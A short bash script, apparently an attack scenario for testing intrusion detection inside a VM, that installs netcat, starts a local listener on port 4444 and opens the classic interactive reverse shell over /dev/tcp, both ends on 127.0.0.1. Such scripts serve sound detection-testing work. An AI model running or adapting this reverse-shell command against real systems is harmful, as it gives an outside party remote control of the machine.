#!/usr/bin/env bash
# Attack: an interactive bash connected to a listener over TCP, the classic
# reverse shell (here both ends are on 127.0.0.1).
# Runs as root inside the VM. Expect: P5.
set -euo pipefail
cd /

if ! command -v nc >/dev/null 2>&1; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq netcat-openbsd >/dev/null
fi

setsid nohup nc -lk 127.0.0.1 4444 </dev/null >/dev/null 2>&1 &
sleep 1
setsid nohup bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' </dev/null >/dev/null 2>&1 &
sleep 1
